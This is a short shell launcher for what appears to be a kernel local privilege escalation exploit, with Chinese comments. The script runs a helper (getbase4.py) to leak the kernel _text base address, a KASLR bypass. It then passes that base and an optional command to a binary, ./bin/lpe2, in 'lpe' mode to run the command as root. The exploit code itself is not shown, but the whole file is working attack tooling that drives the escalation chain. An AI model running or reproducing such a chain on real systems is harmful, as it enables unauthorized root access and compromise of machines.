#!/bin/sh
# 用法: ./root.sh ['要在 root 下执行的命令']
# 自动定位本次启动的 _text 基址（getbase.py），然后跑提权链。
set -e
cd "$(dirname "$0")"
BASE=$(python3 getbase4.py | sed -n 's/.*BASE=\([0-9a-f]*\).*/\1/p' | tail -1)
[ -n "$BASE" ] || { echo "[!] 基址自举失败"; exit 1; }
echo "[*] 本次基址 = 0x$BASE"
if [ -n "$1" ]; then
  MODE=lpe KBASE=0x$BASE CMD="$1" timeout 120 ./bin/lpe2
else
  MODE=lpe KBASE=0x$BASE timeout 120 ./bin/lpe2
fi
